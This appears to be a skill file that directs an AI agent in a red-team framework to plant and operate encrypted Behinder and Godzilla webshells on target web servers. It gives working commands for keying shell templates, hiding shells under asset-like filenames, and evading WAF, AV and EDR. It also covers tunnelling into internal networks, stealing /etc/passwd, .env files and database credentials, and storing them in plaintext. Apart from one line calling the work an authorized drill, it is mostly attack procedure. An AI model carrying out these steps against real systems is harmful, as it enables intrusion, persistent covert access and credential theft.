---
name: webshell-toolkit
description: Starting and using Behinder / Godzilla / AntSword to upload and manage WebShells, maintain access, and operate the target server
whenToUse: When you already have an upload point / file write / command execution and need to land and operate a WebShell
role: exploit
enabled: true
---

# WebShell toolkit (already in place)

Directory `$DSH_HOME/redteam/toolkit/`, Java 25 is installed.

## Iron rule: what you land must be a Behinder shell / Godzilla shell (encrypted shell)

**The user will connect to this entry directly from the console with the Behinder/Godzilla client**, so:
- **By default land only an encrypted Behinder or Godzilla shell**, and persist `shell_type` + `pass_key` (`redteam_webshell_add`).
- **One-liner shells (`?cmd=`), homegrown shells and memory shells do not count as delivery**: the user cannot connect to or interact with them. They may serve only as a **temporary relay** (for example, just to deliver the real shell or build a tunnel), and you must write "temporary relay, not a deliverable entry" in note.
- Generating a Godzilla shell needs the GUI and a person present; **prefer the "generate a Behinder shell without a GUI" route below** — one command produces a deliverable shell.

## Generating a Behinder shell without a GUI (recommended, scriptable)

A Behinder shell just writes the key into the template: key = `md5(connect password)[:16]`. The repo ships the templates:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # connect password (randomly generated; do not use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder wants the first 16 chars of the 32-char md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same idea (the template variable is named $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "connect password $PASS | key $KEY"      # write both to runs/ and to redteam_webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the comment in the template means) — **you must change it to your own password**; the default password hands your shell straight to the defenders.
- When the target has a WAF/AV, use the unicode-escaped variant `shell_uni.jsp`: the key is in escaped form too and must be replaced character by character as `\\u00xx` (python can generate it).
- Verified: all seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp` can have their key swapped by the single `sed` command above.

Godzilla shell (when you need the GUI):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage → Generate: payload java/jsp, encryptor Java_AES_BASE64, random password and key → upload after generating
```

## After upload you must verify that "the user can connect"
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → expect 200 (**do not test with a GET carrying a cmd parameter**; Behinder/Godzilla shells do not respond to plaintext commands).
2. Create a new connection in the Behinder or Godzilla GUI (URL + connect password) and click "Test connection" → it only counts when it connects; then run `id/whoami` in the virtual terminal.
3. The DB record must be complete: `url`, `shell_type=behinder|godzilla`, `pass_key=connect password`, `privilege`, `secret_ref` (evidence file); then **immediately build a suo5 tunnel** (skill `suo5-tunnel`).

## Tool list

| Tool | Startup command | Notes |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic, JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | Supports fully encrypted JSP/PHP/ASPX payloads |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | On first launch choose the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | See skill `suo5-tunnel` |

## Typical flow (authorized drill)
1. **Find a write point**: upload bug / arbitrary file write / backend plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: pick JSP/JSPX/PHP/ASPX for the target language (see "Generating a Behinder shell without a GUI" above); randomly generate the password and record it in `runs/`.
3. **Upload and access**: `curl -s "https://target.example.com/upload/x.jsp"` to confirm a 200; do not put the shell at an obvious path (such as `/shell.jsp`) — use a random filename styled like the static assets.
4. **Manage connections**: add the URL + password in the tool, test the connection; once it works, run commands in the "virtual terminal".
5. **Maintain and exploit**:
   - collect `id/whoami/hostname/uname -a`, system accounts, internal IPs, routes.
   - **immediately start a suo5 tunnel into the internal network** (skill `suo5-tunnel`; this is the standard path into the internal network).
   - grab sensitive files: `/etc/passwd`, configuration files, `.env`, source code, database connection strings → store in `runs/`.
6. **Persist**:
   - `redteam_webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `redteam_access_add` (host/account/method webshell/privilege/session reference)
   - `redteam_vuln_update` to set the entry vulnerability to `exploited`
   - `redteam_http_evidence_add` to save the upload request and the shell access request
   - `redteam_chain_add` (stage=exploit/access)

## Command execution (only for a temporary relay)
If you only need one-shot command execution, prefer an existing RCE or tunnel; there is no need to land a one-liner shell:
```bash
# Example: execute via the temporary one-liner shell (delete it afterwards; it is not a deliverable entry)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; on the command line a suo5 tunnel + normal tools is less trouble
```

## Notes
- Generated shells may only be uploaded to **the target of this authorized drill**; clean up as needed when done (delete files, restore the original state).
- The tool GUIs need a graphical session (`DISPLAY=:10.0` is available).
- Store credentials with `redteam_credential_add`: **write `secret_value` in plaintext** (the panel displays it directly, which makes reuse easy), and also write the evidence file under `runs/` and reference it in `secret_ref`. The asset DB is local only; do not take the DB or its exports off the machine.
- The target may have EDR/AV: test whether the shell survives first, to avoid repeated landings triggering alerts; if landing fails, switch language/encoding (JSP→JSPX→PHP) or switch upload point.
